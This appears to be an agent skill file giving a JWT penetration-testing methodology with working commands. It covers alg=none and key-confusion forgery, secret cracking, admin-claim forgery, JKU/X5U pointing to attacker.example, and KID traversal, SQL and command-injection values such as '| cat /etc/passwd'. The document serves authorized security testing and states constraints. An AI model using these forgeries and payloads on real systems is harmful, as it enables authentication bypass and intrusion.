---
name: jwt-security-testing-guide
description: >
  Complete JWT attack methodology: algorithm confusion, key brute-force,
  claim manipulation, JKU/X5U injection, KID attacks, token replay,
  jwt_tool/jwt_cracker usage. Use when testing JWT implementations for
  security vulnerabilities.
---

# JWT Security Testing Guide

## Purpose

Provide a comprehensive methodology for testing JSON Web Token (JWT)
implementations for security vulnerabilities. This skill covers token
structure analysis, algorithm attacks, claim manipulation, key management
weaknesses, and practical exploitation using standard tools.

## Prerequisites

- jwt_tool (https://github.com/ticarpi/jwt_tool) installed
- jwt-cracker or hashcat for brute-force attacks
- Python 3.x with PyJWT library
- jq for JSON parsing
- Burp Suite or Caido with JWT-related extensions
- openssl for key generation and manipulation
- A valid JWT token obtained from the target application
- Written authorization for testing

## Core Workflow

### Phase 1 — Token Structure Analysis

Decode and examine the JWT without any verification.

```bash
# Decode JWT components manually
TOKEN="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4iLCJpYXQiOjE1MTYyMzkwMjJ9.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"

# Decode header
echo $TOKEN | cut -d. -f1 | base64 -d 2>/dev/null | jq .

# Decode payload
echo $TOKEN | cut -d. -f2 | base64 -d 2>/dev/null | jq .

# Use jwt_tool for full analysis
python3 jwt_tool.py $TOKEN

# Check token expiration
echo $TOKEN | cut -d. -f2 | base64 -d 2>/dev/null | jq '.exp' | \
  xargs -I {} date -d @{}

# Identify key claims to test
echo $TOKEN | cut -d. -f2 | base64 -d 2>/dev/null | jq 'keys'
# Look for: sub, role, admin, iss, aud, iat, exp, nbf, jti
```

Key header fields to note:
- **alg**: Signing algorithm (HS256, RS256, ES256, none)
- **typ**: Token type (usually JWT)
- **kid**: Key ID (potential injection vector)
- **jku**: JWK Set URL (potential SSRF/override vector)
- **x5u**: X.509 URL (potential SSRF/override vector)
- **x5c**: X.509 Certificate Chain (potential key injection)

### Phase 2 — Algorithm Confusion Attacks

Test for algorithm manipulation vulnerabilities.

```bash
# Attack 1: Algorithm "none" — remove signature verification
python3 jwt_tool.py $TOKEN -X a

# Manual "none" attack
python3 -c "
import base64, json
header = base64.urlsafe_b64encode(json.dumps({'alg':'none','typ':'JWT'}).encode()).decode().rstrip('=')
payload = base64.urlsafe_b64encode(json.dumps({
    'sub':'admin','role':'admin','iat':1700000000,'exp':1900000000
}).encode()).decode().rstrip('=')
print(f'{header}.{payload}.')
"

# Attack 2: Algorithm confusion RS256 -> HS256
# If the server uses RS256, obtain the public key and use it as HMAC secret
# Step 1: Get public key
openssl s_client -connect target.example:443 2>/dev/null | \
  openssl x509 -pubkey -noout > public.pem

# Step 2: Use jwt_tool for key confusion
python3 jwt_tool.py $TOKEN -X k -pk public.pem

# Attack 3: Test all algorithm variants
for alg in none None NONE nOnE HS256 HS384 HS512; do
  FORGED=$(python3 jwt_tool.py $TOKEN -X a -I -hc alg -hv "$alg" 2>/dev/null | grep -oP 'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*')
  if [ -n "$FORGED" ]; then
    CODE=$(curl -s -o /dev/null -w "%{http_code}" \
      -H "Authorization: Bearer $FORGED" https://target.example/api/me)
    echo "$alg: HTTP $CODE"
  fi
done
```

### Phase 3 — Secret Key Brute-Force

Attempt to recover weak HMAC signing keys.

```bash
# Using hashcat for JWT cracking (HS256)
echo $TOKEN > jwt.txt
hashcat -a 0 -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt

# Using jwt-cracker (Node.js tool)
jwt-cracker -t $TOKEN -d /usr/share/wordlists/rockyou.txt

# Using jwt_tool with wordlist
python3 jwt_tool.py $TOKEN -C -d /usr/share/wordlists/rockyou.txt

# Using John the Ripper
john jwt.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=HMAC-SHA256

# Quick check for common weak secrets
for secret in "secret" "password" "123456" "key" "admin" "jwt_secret" \
  "changeme" "test" "default" "development"; do
  python3 -c "
import jwt
try:
    decoded = jwt.decode('$TOKEN', '$secret', algorithms=['HS256'])
    print(f'SECRET FOUND: $secret')
    print(decoded)
except jwt.InvalidSignatureError:
    pass
except Exception as e:
    pass
" 2>/dev/null
done

# If key is found, forge arbitrary tokens
python3 -c "
import jwt
token = jwt.encode(
    {'sub': 'admin', 'role': 'admin', 'exp': 1900000000},
    'discovered_secret',
    algorithm='HS256'
)
print(token)
"
```

### Phase 4 — Claim Manipulation

Modify JWT claims to escalate privileges.

```bash
# Using jwt_tool to tamper claims
# Change role claim
python3 jwt_tool.py $TOKEN -I -pc role -pv admin -S hs256 -p "known_secret"

# Change sub (subject) claim
python3 jwt_tool.py $TOKEN -I -pc sub -pv "admin_user_id" -S hs256 -p "known_secret"

# Add new claims
python3 jwt_tool.py $TOKEN -I -pc isAdmin -pv true -S hs256 -p "known_secret"

# Extend expiration
python3 jwt_tool.py $TOKEN -I -pc exp -pv 1900000000 -S hs256 -p "known_secret"

# Test claim injection in Python
python3 -c "
import jwt, json, time

# Forge token with elevated claims
claims = {
    'sub': '1',
    'name': 'admin',
    'role': 'superadmin',
    'iat': int(time.time()),
    'exp': int(time.time()) + 86400,
    'admin': True,
    'groups': ['admins', 'users']
}
token = jwt.encode(claims, 'known_secret', algorithm='HS256')
print(token)
"

# Test each forged token against protected endpoints
FORGED_TOKEN="<forged_token>"
curl -s -H "Authorization: Bearer $FORGED_TOKEN" \
  https://target.example/api/admin/dashboard | jq .
```

### Phase 5 — JKU, X5U, and KID Attacks

Exploit header parameter injection vulnerabilities.

```bash
# JKU (JWK Set URL) Attack — point to attacker-controlled JWKS
# Step 1: Generate RSA key pair
openssl genrsa -out attacker_key.pem 2048
openssl rsa -in attacker_key.pem -pubout -out attacker_pub.pem

# Step 2: Create JWKS file and host on attacker server
python3 -c "
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.backends import default_backend
import json, base64

with open('attacker_pub.pem', 'rb') as f:
    pubkey = serialization.load_pem_public_key(f.read(), backend=default_backend())
nums = pubkey.public_numbers()
n = base64.urlsafe_b64encode(nums.n.to_bytes(256, 'big')).decode().rstrip('=')
e = base64.urlsafe_b64encode(nums.e.to_bytes(3, 'big')).decode().rstrip('=')
jwks = {'keys': [{'kty': 'RSA', 'n': n, 'e': e, 'kid': 'attacker-key', 'use': 'sig'}]}
print(json.dumps(jwks, indent=2))
" > jwks.json

# Step 3: Use jwt_tool for JKU injection
python3 jwt_tool.py $TOKEN -X s -ju "https://attacker.example/.well-known/jwks.json"

# KID (Key ID) Injection attacks
# KID path traversal — read known file as key
python3 jwt_tool.py $TOKEN -I -hc kid -hv "../../dev/null" -S hs256 -p ""

# KID SQL injection
python3 jwt_tool.py $TOKEN -I -hc kid -hv "' UNION SELECT 'secret_key' --" -S hs256 -p "secret_key"

# KID command injection
python3 jwt_tool.py $TOKEN -I -hc kid -hv "| cat /etc/passwd" -S hs256 -p ""

# X5U Attack — inject attacker certificate URL
python3 jwt_tool.py $TOKEN -X s -x5u "https://attacker.example/cert.pem"

# X5C Attack — embed attacker certificate in header
python3 jwt_tool.py $TOKEN -X x5c
```

### Phase 6 — Token Lifecycle Testing

Test token handling, replay, and revocation.

```bash
# Token replay — capture and reuse after logout
TOKEN=$(curl -s -X POST https://target.example/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"test","password":"test"}' | jq -r .token)

# Logout
curl -s -X POST https://target.example/api/auth/logout \
  -H "Authorization: Bearer $TOKEN"

# Attempt reuse after logout
curl -s -H "Authorization: Bearer $TOKEN" \
  https://target.example/api/users/me | jq .

# Token expiration enforcement
# Modify exp to past timestamp and test
python3 jwt_tool.py $TOKEN -I -pc exp -pv 1000000000 -S hs256 -p "known_secret"

# Test refresh token rotation
REFRESH=$(curl -s -X POST https://target.example/api/auth/login \
  -d '{"username":"test","password":"test"}' | jq -r .refresh_token)

# Use refresh token twice — second use should fail if rotation is implemented
curl -s -X POST https://target.example/api/auth/refresh \
  -H "Content-Type: application/json" \
  -d "{\"refresh_token\":\"$REFRESH\"}" | jq .
curl -s -X POST https://target.example/api/auth/refresh \
  -H "Content-Type: application/json" \
  -d "{\"refresh_token\":\"$REFRESH\"}" | jq .

# Cross-service token reuse
curl -s -H "Authorization: Bearer $TOKEN" \
  https://other-service.target.example/api/data | jq .

# Test nbf (not before) claim enforcement
python3 jwt_tool.py $TOKEN -I -pc nbf -pv 1900000000 -S hs256 -p "known_secret"
```

### Phase 7 — Automated Scanning and Reporting

```bash
# Run jwt_tool in full scan mode
python3 jwt_tool.py -t https://target.example/api/me -rh "Authorization: Bearer $TOKEN" -M at

# Use Burp Suite extensions
# - JSON Web Tokens (BApp Store)
# - JWT Editor (PortSwigger)

# Check with nuclei JWT templates
nuclei -u https://target.example -t http/vulnerabilities/jwt/ -H "Authorization: Bearer $TOKEN"

# Document findings with structure:
# For each vulnerability found:
# 1. Attack type (algorithm confusion, weak key, claim manipulation, etc.)
# 2. Forged token used
# 3. HTTP request/response evidence
# 4. Impact assessment
# 5. Remediation recommendation
```

## Quick Reference

| Attack Type            | Tool/Command                     | Severity   |
|------------------------|----------------------------------|------------|
| Algorithm None         | jwt_tool -X a                    | Critical   |
| RS256->HS256 Confusion | jwt_tool -X k -pk public.pem     | Critical   |
| Weak HMAC Key          | hashcat -m 16500 / jwt-cracker   | Critical   |
| Claim Manipulation     | jwt_tool -I -pc claim -pv value  | High-Crit  |
| JKU/X5U Injection      | jwt_tool -X s -ju URL            | Critical   |
| KID Path Traversal     | jwt_tool -I -hc kid -hv path     | High       |
| KID SQL Injection      | jwt_tool -I -hc kid -hv SQLi     | Critical   |
| Token Replay           | curl with captured token         | Medium     |
| Missing Expiration     | Check exp claim presence         | Medium     |
| No Revocation          | Test after logout                | Medium     |

## Recommended Tools

| Tool | Purpose | Install |
|------|---------|---------|
| **jwt_tool** | JWT manipulation, cracking, exploitation | `git clone https://github.com/ticarpi/jwt_tool` |
| **hashcat** | JWT HMAC key cracking (mode 16500) | `apt install hashcat` |
| **john** | JWT secret brute-forcing | `apt install john` |
| **jwt-cracker** | Simple HS256 JWT brute forcer | `npm install -g jwt-cracker` |
| **Burp Suite** | JWT interception and modification | `apt install burpsuite` |
| **nuclei** | JWT vulnerability scanning templates | `go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest` |

> See `/skills/00-tools-reference/SKILL.md` for full tool documentation.

## Constraints

- Only test JWT implementations you have explicit authorization to test
- Do not use forged tokens against production systems without approval
- Key brute-force attacks may be time-intensive; agree on scope limits
- JKU/X5U attacks require hosting infrastructure (use authorized test servers)
- Some JWT libraries handle algorithm confusion differently; test multiple payloads
- Refresh token testing may lock out test accounts — coordinate with the client
- Always document the specific library and version the target uses when possible
- Do not exfiltrate real user tokens from production environments
- KID injection attacks may cause server-side errors — monitor for service disruption
